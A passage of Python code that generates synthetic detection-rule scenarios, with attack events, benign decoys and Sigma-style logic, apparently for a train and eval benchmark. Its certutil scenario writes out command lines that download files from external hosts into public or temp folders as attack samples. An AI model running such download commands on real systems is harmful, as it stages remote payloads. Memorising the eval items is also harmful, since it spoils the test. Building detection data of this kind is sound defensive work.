        par_list = ", ".join(p.rsplit("\\", 1)[-1] for p, _ in req_parents)
        requirements.append(f"Require ParentImage ending with one of: {par_list}.")
    for mode, tokens in req_cmd_groups:
        joined = ", ".join(f"'{t}'" for t in tokens)
        if mode == "all":
            requirements.append(f"Require CommandLine to contain ALL of: {joined}.")
        else:
            requirements.append(f"Require CommandLine to contain at least one of: {joined}.")
    if excl_users:
        requirements.append(f"Exclude activity executed by User: {', '.join(excl_users)}.")
    if excl_parents:
        ep_list = ", ".join(p.rsplit("\\", 1)[-1] for p, _ in excl_parents)
        requirements.append(f"Exclude events where ParentImage ends with: {ep_list}.")
    if excl_tokens:
        tok_list = ", ".join(f"'{t}'" for t in excl_tokens)
        requirements.append(f"Exclude events where CommandLine contains: {tok_list}.")

    context_parts: list[str] = []
    if excl_users:
        context_parts.append(f"Legitimate runs by {', '.join(excl_users)} must be excluded.")
    if excl_parents:
        ep_list = ", ".join(p.rsplit("\\", 1)[-1] for p, _ in excl_parents)
        context_parts.append(f"Routine executions spawned by {ep_list} are benign.")
    if excl_tokens:
        context_parts.append(f"Approved references to {', '.join(excl_tokens)} must not alert.")
    context = " ".join(context_parts) if context_parts else "Benign administrative invocations must not alert."

    return ScenarioBlueprint(
        title=title,
        description=_phrase_ticket(rng, summary, context),
        requirements=requirements,
        positives=_sample_events(rng, positives, 6, 10),
        hard_negatives=_sample_events(rng, hard_negs, 8, 12),
        detection=detection,
        level=level,
    )


def _make_wnc_family(
    rng: random.Random,
    *,
    title: str,
    summary: str,
    proto: str,
    ports: list[int] | None,
    images: list[str] | None = None,
    image_path_contains: list[str] | None = None,
    external_only: bool = True,
    exclude_loopback: bool = False,
    exclude_users: list[str] | None = None,
    exclude_hosts: list[str] | None = None,
    level: str = "high",
) -> ScenarioBlueprint:
    """Build a windows_network_connection family with realistic network decoys."""
    excl_users = exclude_users or []
    excl_hosts = exclude_hosts or []
    active_ports = ports if ports is not None else [443, 8443, 8080]
    benign_ports = [p for p in (80, 443, 8080, 53, 88, 9100, 8530) if p not in active_ports]

    def _pick_image(idx: int) -> str:
        if images:
            return images[idx % len(images)]
        assert image_path_contains is not None
        folder = image_path_contains[idx % len(image_path_contains)]
        user_short = _short_user(_rand_user(rng))
        if folder == "\\Users\\Public\\":
            return f"C:\\Users\\Public\\{_rand_payload(rng, 'exe')}"
        if folder == "\\AppData\\Local\\Temp\\":
            return f"C:\\Users\\{user_short}\\AppData\\Local\\Temp\\{_rand_payload(rng, 'exe')}"
        if folder == "\\Users\\":
            return f"C:\\Users\\{user_short}\\Downloads\\{_rand_payload(rng, 'exe')}"
        return f"C:{folder}{_rand_payload(rng, 'exe')}"

    positives: list[dict[str, Any]] = []
    for idx in range(max(6, len(active_ports) * 2)):
        port = active_ports[idx % len(active_ports)]
        dst_ip = _rand_ext_ip(rng) if external_only else _rand_int_ip(rng)
        dst_host = _rand_ext_domain(rng) if external_only else rng.choice(_INT_DOMAINS)
        positives.append(
            _wnc_event(
                image=_pick_image(idx),
                user=_rand_user(rng),
                proto=proto,
                src_ip=_rand_int_ip(rng),
                dst_ip=dst_ip,
                dst_port=port,
                dst_host=dst_host,
                initiated="true",
                label=1,
                hard_negative=False,
            )
        )

    hard_negs: list[dict[str, Any]] = []
    # 1. Inbound (Initiated == "false") on same binary and port.
    for idx in range(2):
        hard_negs.append(
            _wnc_event(
                image=_pick_image(idx),
                user=_rand_user(rng),
                proto=proto,
                src_ip=_rand_int_ip(rng),
                dst_ip=_rand_ext_ip(rng) if external_only else _rand_int_ip(rng),
                dst_port=active_ports[idx % len(active_ports)],
                dst_host=_rand_ext_domain(rng) if external_only else rng.choice(_INT_DOMAINS),
                initiated="false",
                label=0,
                hard_negative=True,
            )
        )
    # 2. Internal RFC 1918 destinations when external_only is required.
    if external_only:
        for idx, ip_val in enumerate(("10.10.5.20", "172.16.8.14", "192.168.12.33", "127.0.0.1")):
            hard_negs.append(
                _wnc_event(
                    image=_pick_image(idx),
                    user=_rand_user(rng),
                    proto=proto,
                    src_ip=_rand_int_ip(rng),
                    dst_ip=ip_val,
                    dst_port=active_ports[idx % len(active_ports)],
                    dst_host="localhost" if ip_val == "127.0.0.1" else rng.choice(_INT_DOMAINS),
                    initiated="true",
                    label=0,
                    hard_negative=True,
                )
            )
    elif exclude_loopback:
        for idx in range(2):
            hard_negs.append(
                _wnc_event(
                    image=_pick_image(idx),
                    user=_rand_user(rng),
                    proto=proto,
                    src_ip="127.0.0.1",
                    dst_ip="127.0.0.1",
                    dst_port=active_ports[idx % len(active_ports)],
                    dst_host="localhost",
                    initiated="true",
                    label=0,
                    hard_negative=True,
                )
            )
    # 3. Excluded users performing the exact same connection.
    for idx, ex_user in enumerate(excl_users):
        hard_negs.append(
            _wnc_event(
                image=_pick_image(idx),
                user=ex_user,
                proto=proto,
                src_ip=_rand_int_ip(rng),
                dst_ip=_rand_ext_ip(rng) if external_only else _rand_int_ip(rng),
                dst_port=active_ports[idx % len(active_ports)],
                dst_host=_rand_ext_domain(rng) if external_only else rng.choice(_INT_DOMAINS),
                initiated="true",
                label=0,
                hard_negative=True,
            )
        )
    # 4. Excluded destination hostnames.
    for idx, ex_host in enumerate(excl_hosts):
        host_val = f"sub.{ex_host.lstrip('.')}" if ex_host.startswith(".") else ex_host
        hard_negs.append(
            _wnc_event(
                image=_pick_image(idx),
                user=_rand_user(rng),
                proto=proto,
                src_ip=_rand_int_ip(rng),
                dst_ip=_rand_ext_ip(rng) if external_only else _rand_int_ip(rng),
                dst_port=active_ports[idx % len(active_ports)],
                dst_host=host_val,
                initiated="true",
                label=0,
                hard_negative=True,
            )
        )
    # 5. Wrong port (when ports are restricted) or wrong protocol.
    if ports is not None:
        for idx in range(2):
            hard_negs.append(
                _wnc_event(
                    image=_pick_image(idx),
                    user=_rand_user(rng),
                    proto=proto,
                    src_ip=_rand_int_ip(rng),
                    dst_ip=_rand_ext_ip(rng) if external_only else _rand_int_ip(rng),
                    dst_port=benign_ports[idx % len(benign_ports)],
                    dst_host=_rand_ext_domain(rng) if external_only else rng.choice(_INT_DOMAINS),
                    initiated="true",
                    label=0,
                    hard_negative=True,
                )
            )
    other_proto = "udp" if proto == "tcp" else "tcp"
    hard_negs.append(
        _wnc_event(
            image=_pick_image(0),
            user=_rand_user(rng),
            proto=other_proto,
            src_ip=_rand_int_ip(rng),
            dst_ip=_rand_ext_ip(rng) if external_only else _rand_int_ip(rng),
            dst_port=active_ports[0],
            dst_host=_rand_ext_domain(rng) if external_only else rng.choice(_INT_DOMAINS),
            initiated="true",
            label=0,
            hard_negative=True,
        )
    )
    # 6. If matching by path contains, add standard System32 binary on same port.
    if image_path_contains:
        hard_negs.append(
            _wnc_event(
                image="C:\\Windows\\System32\\svchost.exe",
                user="NT AUTHORITY\\NETWORK SERVICE",
                proto=proto,
                src_ip=_rand_int_ip(rng),
                dst_ip=_rand_ext_ip(rng) if external_only else _rand_int_ip(rng),
                dst_port=active_ports[0],
                dst_host=_rand_ext_domain(rng) if external_only else rng.choice(_INT_DOMAINS),
                initiated="true",
                label=0,
                hard_negative=True,
            )
        )

    sel: dict[str, Any] = {
        "Initiated": "true",
        "Protocol": proto,
    }
    requirements: list[str] = []
    if images:
        img_suffixes = sorted({"\\" + img.rsplit("\\", 1)[-1] for img in images})
        sel["Image|endswith"] = img_suffixes[0] if len(img_suffixes) == 1 else img_suffixes
        img_names = ", ".join(s.lstrip(chr(92)) for s in img_suffixes)
        requirements.append(
            rng.choice(
                (
                    f"Target binary path (Image) ends with: {img_names}.",
                    f"Initiating executable Image suffix is one of: {img_names}.",
                    f"Alert only when Image ends with: {img_names}.",
                    f"Scope to process Image ending in: {img_names}.",
                )
            )
        )
    if image_path_contains:
        sel["Image|contains"] = image_path_contains[0] if len(image_path_contains) == 1 else image_path_contains
        p_joined = ", ".join(repr(p) for p in image_path_contains)
        requirements.append(
            rng.choice(
                (
                    f"Process path (Image) includes: {p_joined}.",
                    f"Trigger when Image contains directory fragment: {p_joined}.",
                    f"Executable Image matches substring: {p_joined}.",
                )
            )
        )
    if ports is not None:
        sel["DestinationPort"] = ports[0] if len(ports) == 1 else ports
        requirements.append(
            rng.choice(
                (
                    f"Outbound {proto} traffic (Initiated='true') targeting DestinationPort {ports}.",
                    f"Focus on Initiated='true' {proto} connections to port(s) {ports}.",
                    f"Protocol must be '{proto}' with Initiated set to 'true' and DestinationPort in {ports}.",
                    f"Restrict to outbound ({proto}, Initiated='true') sessions on DestinationPort {ports}.",
                )
            )
        )
    else:
        requirements.append(
            rng.choice(
                (
                    f"Outbound {proto} session where Initiated is 'true'.",
                    f"Only flag Initiated='true' traffic using Protocol '{proto}'.",
                    f"Match outbound connections (Initiated='true', Protocol='{proto}').",
                )
            )
        )

    detection: dict[str, Any] = {"selection": sel}
    filters: list[str] = []
    if external_only:
        detection["filter_private_ip"] = {
            "DestinationIp|startswith": ["10.", "172.16.", "192.168.", "127."],
        }
        filters.append("filter_private_ip")
        requirements.append(
            rng.choice(
                (
                    "Ignore RFC1918 and loopback destinations (DestinationIp prefixes '10.', '172.16.', '192.168.', '127.').",
                    "Filter out private/loopback DestinationIp ranges starting with '10.', '172.16.', '192.168.', or '127.'.",
                    "Suppress internal traffic whose DestinationIp begins with '10.', '172.16.', '192.168.', '127.'.",
                    "Do not fire on local/private DestinationIp prefixes: '10.', '172.16.', '192.168.', '127.'.",
                )
            )
        )
    elif exclude_loopback:
        detection["filter_loopback"] = {"DestinationIp|startswith": "127."}
        filters.append("filter_loopback")
        requirements.append(
            rng.choice(
                (
                    "Ignore localhost traffic where DestinationIp begins with '127.'.",
                    "Filter out loopback DestinationIp prefix '127.'.",
                )
            )
        )

    if excl_users:
        detection["filter_user"] = {"User": excl_users[0] if len(excl_users) == 1 else excl_users}
        filters.append("filter_user")
        u_list = ", ".join(excl_users)
        requirements.append(
            rng.choice(
                (
                    f"Suppress activity under account(s) User={u_list}.",
                    f"Filter out connections run by User: {u_list}.",
                    f"Allowlisted User account(s): {u_list}.",
                )
            )
        )
    if excl_hosts:
        detection["filter_host"] = {
            "DestinationHostname|endswith": excl_hosts[0] if len(excl_hosts) == 1 else excl_hosts,
        }
        filters.append("filter_host")
        h_list = ", ".join(excl_hosts)
        requirements.append(
            rng.choice(
                (
                    f"Ignore approved DestinationHostname suffix(es): {h_list}.",
                    f"Do not alert when DestinationHostname ends with {h_list}.",
                    f"Allowlist connections to DestinationHostname ending in {h_list}.",
                )
            )
        )

    if len(filters) == 1:
        detection["condition"] = f"selection and not {filters[0]}"
    elif len(filters) > 1:
        detection["condition"] = "selection and not 1 of filter_*"
    else:
        detection["condition"] = "selection"

    ctx_parts: list[str] = []
    if external_only:
        ctx_parts.append("Internal private subnets and loopback traffic must be excluded.")
    if excl_users:
        ctx_parts.append(f"Authorized automation under {', '.join(excl_users)} is expected.")
    if excl_hosts:
        ctx_parts.append(f"Connections to approved hosts ending in {', '.join(excl_hosts)} are benign.")
    context = " ".join(ctx_parts) if ctx_parts else "Inbound connections and benign services must not alert."

    return ScenarioBlueprint(
        title=title,
        description=_phrase_ticket(rng, summary, context),
        requirements=requirements,
        positives=_sample_events(rng, positives, 6, 10),
        hard_negatives=_sample_events(rng, hard_negs, 8, 12),
        detection=detection,
        level=level,
    )


def _make_wrs_family(
    rng: random.Random,
    *,
    title: str,
    summary: str,
    target_patterns: list[str],
    target_examples: list[str],
    attack_details: list[str],
    details_mode: str,
    details_tokens: list[str],
    benign_details: list[str],
    attack_images: list[str],
    require_images: list[str] | None = None,
    exclude_images: list[str] | None = None,
    exclude_users: list[str] | None = None,
    exclude_details: list[str] | None = None,
    level: str = "high",
) -> ScenarioBlueprint:
    """Build a windows_registry_set family with explicit value and process exclusions."""
    excl_images = exclude_images or []
    excl_users = exclude_users or []
    excl_details = exclude_details or []
    req_images = require_images or []

    pos_images = req_images if req_images else attack_images
    positives: list[dict[str, Any]] = []
    for idx in range(max(6, len(target_examples), len(attack_details))):
        positives.append(
            _wrs_event(
                image=pos_images[idx % len(pos_images)],
                target=target_examples[idx % len(target_examples)],
                details=attack_details[idx % len(attack_details)],
                user=_rand_user(rng),
                label=1,
                hard_negative=False,
            )
        )

    hard_negs: list[dict[str, Any]] = []
    # 1. Same registry key modified with benign/safe Details value (varied across images and targets).
    for rep in range(2):
        for idx, bdet in enumerate(benign_details):
            hard_negs.append(
                _wrs_event(
                    image=pos_images[(idx + rep) % len(pos_images)],
                    target=target_examples[(idx + rep) % len(target_examples)],
                    details=bdet,
                    user=_rand_user(rng),
                    label=0,
                    hard_negative=True,
                )
            )
    # 2. Attack value written by excluded process Image (varied across targets and attack details).
    for rep in range(2):
        for idx, ex_img in enumerate(excl_images):
            hard_negs.append(
                _wrs_event(
                    image=ex_img,
                    target=target_examples[(idx + rep) % len(target_examples)],
                    details=attack_details[(idx + rep) % len(attack_details)],
                    user=(
                        "NT AUTHORITY\\SYSTEM"
                        if "svchost" in ex_img.lower() or "tiworker" in ex_img.lower()
                        else _rand_user(rng)
                    ),
                    label=0,
                    hard_negative=True,
                )
            )
    # 3. Attack value written by excluded User (varied across images and targets).
    for rep in range(2):
        for idx, ex_user in enumerate(excl_users):
            hard_negs.append(
                _wrs_event(
                    image=pos_images[(idx + rep) % len(pos_images)],
                    target=target_examples[(idx + rep) % len(target_examples)],
                    details=attack_details[(idx + rep) % len(attack_details)],
                    user=ex_user,
                    label=0,
                    hard_negative=True,
                )
            )
    # 4. Attack key with excluded Details token.
    for rep in range(2):
        for idx, edet in enumerate(excl_details):
            hard_negs.append(
                _wrs_event(
                    image=pos_images[(idx + rep) % len(pos_images)],
                    target=target_examples[(idx + rep) % len(target_examples)],
                    details=edet,
                    user=_rand_user(rng),
                    label=0,
                    hard_negative=True,
                )
            )
    # 5. If require_images is set, add non-matching processes writing the same value.
    if req_images:
        for idx, non_img in enumerate(("C:\\Windows\\System32\\svchost.exe", "C:\\Windows\\System32\\services.exe")):
            hard_negs.append(
                _wrs_event(
                    image=non_img,
                    target=target_examples[idx % len(target_examples)],
                    details=attack_details[idx % len(attack_details)],
                    user="NT AUTHORITY\\SYSTEM",
                    label=0,
                    hard_negative=True,
                )
            )
    # 6. Same target key touched with non-SetValue EventType (CreateKey / DeleteValue).
    for idx, non_etype in enumerate(("CreateKey", "DeleteValue", "RenameKey")):
        hard_negs.append(
            _wrs_event(
                image=pos_images[idx % len(pos_images)],
                target=target_examples[idx % len(target_examples)],
                details=attack_details[idx % len(attack_details)],
                user=_rand_user(rng),
                event_type=non_etype,
                label=0,
                hard_negative=True,
            )
        )

    sel: dict[str, Any] = {
        "EventType": "SetValue",
        "TargetObject|contains": target_patterns[0] if len(target_patterns) == 1 else target_patterns,
    }
    t_joined = ", ".join(repr(p) for p in target_patterns)
    requirements = [
        rng.choice(
            (
                f"Registry value-write events (EventType='SetValue') targeting TargetObject containing {t_joined}.",
                f"Monitor EventType 'SetValue' where TargetObject includes {t_joined}.",
                f"Alert on SetValue writes (EventType='SetValue') to TargetObject matching substring {t_joined}.",
                f"Scope to registry SetValue operations whose TargetObject contains {t_joined}.",
            )
        )
    ]
    if details_mode == "exact":
        sel["Details"] = details_tokens[0] if len(details_tokens) == 1 else details_tokens
        d_joined = ", ".join(repr(d) for d in details_tokens)
        requirements.append(
            rng.choice(
                (
                    f"Written value Details equals {d_joined}.",
                    f"Only trigger when Details is exactly {d_joined}.",
                    f"Value data (Details) must match {d_joined}.",
                    f"Check that Details equals one of: {d_joined}.",
                )
            )
        )
    elif details_mode == "contains":
        sel["Details|contains"] = details_tokens[0] if len(details_tokens) == 1 else details_tokens
        d_joined = ", ".join(repr(d) for d in details_tokens)
        requirements.append(
            rng.choice(
                (
                    f"Registry Details contains any of: {d_joined}.",
                    f"Value payload (Details) includes substring: {d_joined}.",
                    f"Look for Details matching fragment(s): {d_joined}.",
                )
            )
        )
    elif details_mode == "any":
        requirements.append(
            rng.choice(
                (
                    "Any value written to the target path is suspicious unless allowlisted.",
                    "Flag all non-excluded SetValue updates to this registry key regardless of Details.",
                )
            )
        )

    if req_images:
        req_suffixes = sorted({"\\" + img.rsplit("\\", 1)[-1] for img in req_images})
        sel["Image|endswith"] = req_suffixes[0] if len(req_suffixes) == 1 else req_suffixes
        r_names = ", ".join(s.lstrip(chr(92)) for s in req_suffixes)
        requirements.append(
            rng.choice(
                (
                    f"Limit to writer Image ending with: {r_names}.",
                    f"Only fire when modifying Image suffix is: {r_names}.",
                )
            )
        )

    detection: dict[str, Any] = {"selection": sel}
    filters: list[str] = []
    if excl_images:
        ex_suffixes = sorted({"\\" + img.rsplit("\\", 1)[-1] for img in excl_images})
        detection["filter_img"] = {
            "Image|endswith": ex_suffixes[0] if len(ex_suffixes) == 1 else ex_suffixes,
        }
        filters.append("filter_img")
        e_names = ", ".join(s.lstrip(chr(92)) for s in ex_suffixes)
        requirements.append(
            rng.choice(
                (
                    f"Ignore trusted writer Image ending in: {e_names}.",
                    f"Suppress updates performed by Image suffix: {e_names}.",
                    f"Filter out registry writes from Image ending with: {e_names}.",
                )
            )
        )
    if excl_users:
        detection["filter_user"] = {"User": excl_users[0] if len(excl_users) == 1 else excl_users}
        filters.append("filter_user")
        u_joined = ", ".join(excl_users)
        requirements.append(
            rng.choice(
                (
                    f"Allowlist changes under User: {u_joined}.",
                    f"Filter out activity by User account(s): {u_joined}.",
                    f"Do not alert when User is {u_joined}.",
                )
            )
        )
    if excl_details:
        detection["filter_details"] = {
            "Details|contains": excl_details[0] if len(excl_details) == 1 else excl_details,
        }
        filters.append("filter_details")
        ed_joined = ", ".join(repr(d) for d in excl_details)
        requirements.append(
            rng.choice(
                (
                    f"Suppress benign Details containing: {ed_joined}.",
                    f"Ignore writes whose Details mentions: {ed_joined}.",
                )
            )
        )

    if len(filters) == 1:
        detection["condition"] = f"selection and not {filters[0]}"
    elif len(filters) > 1:
        detection["condition"] = "selection and not 1 of filter_*"
    else:
        detection["condition"] = "selection"

    ctx_parts: list[str] = []
    if excl_images:
        names = ", ".join(p.rsplit("\\", 1)[-1] for p in excl_images)
        ctx_parts.append(f"Trusted OS and installer updates from {names} must be ignored.")
    if excl_users:
        ctx_parts.append(f"Changes made by {', '.join(excl_users)} are authorized.")
    if excl_details:
        ctx_parts.append(f"Expected values referencing {', '.join(excl_details)} are benign.")
    context = " ".join(ctx_parts) if ctx_parts else "Benign registry updates must be ignored."

    return ScenarioBlueprint(
        title=title,
        description=_phrase_ticket(rng, summary, context),
        requirements=requirements,
        positives=_sample_events(rng, positives, 6, 10),
        hard_negatives=_sample_events(rng, hard_negs, 8, 12),
        detection=detection,
        level=level,
    )


def _make_la_family(
    rng: random.Random,
    *,
    title: str,
    summary: str,
    exes: list[tuple[str, str]],
    cmd_variants: list[tuple[str, str]],
    req_cmd_groups: list[tuple[str, list[str]]],
    benign_cmds: list[str],
    require_parents: list[str] | None = None,
    exclude_parents: list[str] | None = None,
    exclude_cwds: list[str] | None = None,
    exclude_cmd_tokens: list[str] | None = None,
    exclude_root_auid0: bool = False,
    exclude_auids: list[int] | None = None,
    key_name: str = "execve_monitor",
    level: str = "high",
) -> ScenarioBlueprint:
    """Build a linux_auditd family with parametric exclusions and near-miss decoys."""
    req_parents = require_parents or []
    excl_parents = exclude_parents or []
    excl_cwds = exclude_cwds or []
    excl_tokens = exclude_cmd_tokens or []
    excl_auids = exclude_auids or []

    default_parents = ["/usr/bin/bash", "/usr/bin/sh", "/usr/bin/dash"]
    active_parents = req_parents if req_parents else default_parents

    positives: list[dict[str, Any]] = []
    for idx, (cmd_text, cwd) in enumerate(cmd_variants):
        exe_path, comm = exes[idx % len(exes)]
        _, uid = rng.choice(_LINUX_USERS)
        positives.append(
            _la_event(
                exe=exe_path,
                comm=comm,
                cmdline=cmd_text,
                uid=uid,
                auid=uid,
                parent_exe=active_parents[idx % len(active_parents)],
                cwd=cwd,
                key=key_name,
                label=1,
                hard_negative=False,
            )
        )

    hard_negs: list[dict[str, Any]] = []
    # 1. Benign invocations of the exact same binary lacking required flags.
    for idx, bcmd in enumerate(benign_cmds):
        exe_path, comm = exes[idx % len(exes)]
        _, uid = rng.choice(_LINUX_USERS)
        hard_negs.append(
            _la_event(
                exe=exe_path,
                comm=comm,
                cmdline=bcmd,
                uid=uid,
                auid=uid,
                parent_exe=active_parents[idx % len(active_parents)],
                cwd="/home/alice",
                key=key_name,
                label=0,
                hard_negative=True,
            )
        )
    # 2. Attack command under excluded parent executables.
    for idx, ep in enumerate(excl_parents):
        exe_path, comm = exes[idx % len(exes)]
        cmd_text, cwd = cmd_variants[idx % len(cmd_variants)]
        hard_negs.append(
            _la_event(
                exe=exe_path,
                comm=comm,
                cmdline=cmd_text,
                uid=0,
                auid=1000,
                parent_exe=ep,
                cwd=cwd,
                key=key_name,
                label=0,
                hard_negative=True,
            )
        )
    # 3. Attack command executed from excluded working directories.
    for idx, ecwd in enumerate(excl_cwds):
        exe_path, comm = exes[idx % len(exes)]
        cmd_text, _ = cmd_variants[idx % len(cmd_variants)]
        _, uid = rng.choice(_LINUX_USERS)
        hard_negs.append(
            _la_event(
                exe=exe_path,
                comm=comm,
                cmdline=cmd_text,
                uid=uid,
                auid=uid,
                parent_exe=active_parents[idx % len(active_parents)],
                cwd=ecwd,
                key=key_name,
                label=0,
                hard_negative=True,
            )
        )
    # 4. Attack command containing excluded trusted string/domain/IP.
    for idx, tok in enumerate(excl_tokens):
        exe_path, comm = exes[idx % len(exes)]
        cmd_text, cwd = cmd_variants[idx % len(cmd_variants)]
        _, uid = rng.choice(_LINUX_USERS)
        hard_negs.append(
            _la_event(
                exe=exe_path,
                comm=comm,
                cmdline=f"{cmd_text} # {tok}" if tok.startswith("http") is False else f"{cmd_text} {tok}",
                uid=uid,
                auid=uid,
                parent_exe=active_parents[idx % len(active_parents)],
                cwd=cwd,
                key=key_name,
                label=0,
                hard_negative=True,
            )
        )
    # 5. Root automated job (uid=0, auid=0).
    if exclude_root_auid0:
        for idx in range(2):
            exe_path, comm = exes[idx % len(exes)]
            cmd_text, cwd = cmd_variants[idx % len(cmd_variants)]
            hard_negs.append(
                _la_event(
                    exe=exe_path,
                    comm=comm,
                    cmdline=cmd_text,
                    uid=0,
                    auid=0,
                    parent_exe=active_parents[idx % len(active_parents)],
                    cwd=cwd,
                    key=key_name,
                    label=0,
                    hard_negative=True,
                )
            )
    # 6. Excluded auids.
    for idx, ea in enumerate(excl_auids):
        exe_path, comm = exes[idx % len(exes)]
        cmd_text, cwd = cmd_variants[idx % len(cmd_variants)]
        hard_negs.append(
            _la_event(
                exe=exe_path,
                comm=comm,
                cmdline=cmd_text,
                uid=ea,
                auid=ea,
                parent_exe=active_parents[idx % len(active_parents)],
                cwd=cwd,
                key=key_name,
                label=0,
                hard_negative=True,
            )
        )
    # 7. Non-matching parent when require_parents is active.
    if req_parents:
        for idx, np in enumerate(("/usr/bin/systemd", "/usr/sbin/sshd", "/usr/bin/login")):
            exe_path, comm = exes[idx % len(exes)]
            cmd_text, cwd = cmd_variants[idx % len(cmd_variants)]
            _, uid = rng.choice(_LINUX_USERS)
            hard_negs.append(
                _la_event(
                    exe=exe_path,
                    comm=comm,
                    cmdline=cmd_text,
                    uid=uid,
                    auid=uid,
                    parent_exe=np,
                    cwd=cwd,
                    key=key_name,
                    label=0,
                    hard_negative=True,
                )
            )

    detection: dict[str, Any] = {}
    sel_names: list[str] = []
    exe_suffixes = sorted({"/" + e.rsplit("/", 1)[-1] for e, _ in exes})
    detection["selection_exe"] = {
        "exe|endswith": exe_suffixes[0] if len(exe_suffixes) == 1 else exe_suffixes,
    }
    sel_names.append("selection_exe")

    if req_parents:
        par_suffixes = sorted({"/" + p.rsplit("/", 1)[-1] for p in req_parents})
        detection["selection_parent"] = {
            "parent_exe|endswith": par_suffixes[0] if len(par_suffixes) == 1 else par_suffixes,
        }
        sel_names.append("selection_parent")

    for g_idx, (mode, tokens) in enumerate(req_cmd_groups):
        key = f"selection_cmd_{g_idx + 1}"
        field_key = "cmdline|contains|all" if mode == "all" else "cmdline|contains"
        detection[key] = {field_key: tokens[0] if len(tokens) == 1 else tokens}
        sel_names.append(key)

    filters: list[str] = []
    if excl_parents:
        ep_suffixes = sorted({"/" + p.rsplit("/", 1)[-1] for p in excl_parents})
        detection["filter_parent"] = {
            "parent_exe|endswith": ep_suffixes[0] if len(ep_suffixes) == 1 else ep_suffixes,
        }
        filters.append("filter_parent")
    if excl_cwds:
        detection["filter_cwd"] = {
            "cwd|startswith": excl_cwds[0] if len(excl_cwds) == 1 else excl_cwds,
        }
        filters.append("filter_cwd")
    if excl_tokens:
        detection["filter_cmd"] = {
            "cmdline|contains": excl_tokens[0] if len(excl_tokens) == 1 else excl_tokens,
        }
        filters.append("filter_cmd")
    if exclude_root_auid0:
        detection["filter_root_system"] = {"uid": 0, "auid": 0}
        filters.append("filter_root_system")
    if excl_auids:
        detection["filter_auid"] = {"auid": excl_auids[0] if len(excl_auids) == 1 else excl_auids}
        filters.append("filter_auid")

    sel_expr = " and ".join(sel_names)
    if len(filters) == 1:
        detection["condition"] = f"{sel_expr} and not {filters[0]}"
    elif len(filters) > 1:
        detection["condition"] = f"{sel_expr} and not 1 of filter_*"
    else:
        detection["condition"] = sel_expr

    requirements = [f"Match exe ending with: {', '.join(exe_suffixes)}."]
    if req_parents:
        par_list = ", ".join("/" + p.rsplit("/", 1)[-1] for p in req_parents)
        requirements.append(f"Require parent_exe ending with one of: {par_list}.")
    for mode, tokens in req_cmd_groups:
        joined = ", ".join(repr(t) for t in tokens)
        if mode == "all":
            requirements.append(f"Require cmdline to contain ALL of: {joined}.")
        else:
            requirements.append(f"Require cmdline to contain at least one of: {joined}.")
    if excl_parents:
        ep_list = ", ".join("/" + p.rsplit("/", 1)[-1] for p in excl_parents)
        requirements.append(f"Exclude events where parent_exe ends with: {ep_list}.")
    if excl_cwds:
        requirements.append(f"Exclude events where cwd starts with: {', '.join(repr(c) for c in excl_cwds)}.")
    if excl_tokens:
        requirements.append(f"Exclude events where cmdline contains: {', '.join(repr(t) for t in excl_tokens)}.")
    if exclude_root_auid0:
        requirements.append("Exclude automated root system tasks where both uid is 0 and auid is 0.")
    if excl_auids:
        requirements.append(f"Exclude events with auid in {excl_auids}.")

    ctx_parts: list[str] = []
    if excl_parents:
        ctx_parts.append(f"Automation spawned by {', '.join(excl_parents)} is authorized.")
    if excl_cwds:
        ctx_parts.append(f"Tasks running inside {', '.join(excl_cwds)} are expected.")
    if excl_tokens:
        ctx_parts.append(f"Traffic referencing {', '.join(excl_tokens)} is approved.")
    if exclude_root_auid0:
        ctx_parts.append("Non-interactive root cron/system tasks (uid=0, auid=0) must be excluded.")
    if excl_auids:
        ctx_parts.append(f"Authorized service accounts with auid in {excl_auids} must be excluded.")
    context = " ".join(ctx_parts) if ctx_parts else "Benign command invocations must not alert."

    return ScenarioBlueprint(
        title=title,
        description=_phrase_ticket(rng, summary, context),
        requirements=requirements,
        positives=_sample_events(rng, positives, 6, 10),
        hard_negatives=_sample_events(rng, hard_negs, 8, 12),
        detection=detection,
        level=level,
    )


# ---------------------------------------------------------------------------
# Schema 1: windows_process_creation (10 train, 7 eval, 6 fresh = 23 families)
# ---------------------------------------------------------------------------


def _wpc_train_certutil(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("NT AUTHORITY\\SYSTEM", "CORP\\svc_pki"))
    excl_dom = rng.choice(("pki.corp.local", "crl.corp.local"))
    dom1, dom2, ip1 = _rand_ext_domain(rng), _rand_ext_domain(rng), _rand_ext_ip(rng)
    f1, f2, f3 = _rand_payload(rng, "bin"), _rand_payload(rng, "dat"), _rand_payload(rng, "dll")
    return _make_wpc_cmd_family(
        rng,
        title="Certutil Remote File Download",
        summary="Detect certutil.exe abusing URL cache or verify switches to download files from remote HTTP(S) endpoints.",
        images=[("C:\\Windows\\System32\\certutil.exe", "CertUtil.exe")],
        cmd_variants=[
            (f"certutil.exe -urlcache -split -f http://{dom1}/{f1} C:\\Users\\Public\\{f1}", "C:\\Users\\Public\\"),
            (f"certutil.exe -urlcache -f https://{ip1}/dl/{f2} C:\\Windows\\Temp\\{f2}", "C:\\Windows\\Temp\\"),
            (f"certutil.exe -verifyctl -f http://{dom2}/{f3} C:\\Users\\Public\\{f3}", "C:\\Users\\Public\\"),
            (f"certutil.exe -verifyctl -split https://{dom1}/bin/{f1}", "C:\\ProgramData\\"),
            (f"certutil -urlcache -split -f http://{ip1}/{f2} C:\\ProgramData\\{f2}", "C:\\ProgramData\\"),
            (f"certutil.exe -urlcache -f https://{dom2}/stage/{f3}", "C:\\Users\\Public\\"),
        ],
        req_cmd_groups=[("any", ["-urlcache", "-verifyctl"]), ("any", ["http://", "https://"])],
        benign_cmds=[
            "certutil.exe -hashfile C:\\Users\\alice\\Downloads\\archive.zip SHA256",
            "certutil.exe -store MY",
            "certutil.exe -verify C:\\Temp\\cert.cer",
            "certutil.exe -encode C:\\Temp\\in.txt C:\\Temp\\out.b64",
        ],
        exclude_users=[excl_user],
        exclude_cmd_tokens=[excl_dom],
    )


def _wpc_train_schtasks(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\svc_deploy", "CORP\\svc_patch"))
    staging = rng.choice(
        (["\\Users\\Public\\", "\\AppData\\Local\\Temp\\"], ["\\ProgramData\\", "\\AppData\\Roaming\\"])
    )
    p1, p2 = staging[0], staging[1]
    f1, f2 = _rand_payload(rng, "exe"), _rand_payload(rng, "bat")
    return _make_wpc_cmd_family(
        rng,
        title="Scheduled Task Creation Pointing to User-Writable Path",
        summary="Detect schtasks.exe creating scheduled tasks whose action executes binaries or scripts from user-writable staging directories.",
        images=[("C:\\Windows\\System32\\schtasks.exe", "schtasks.exe")],
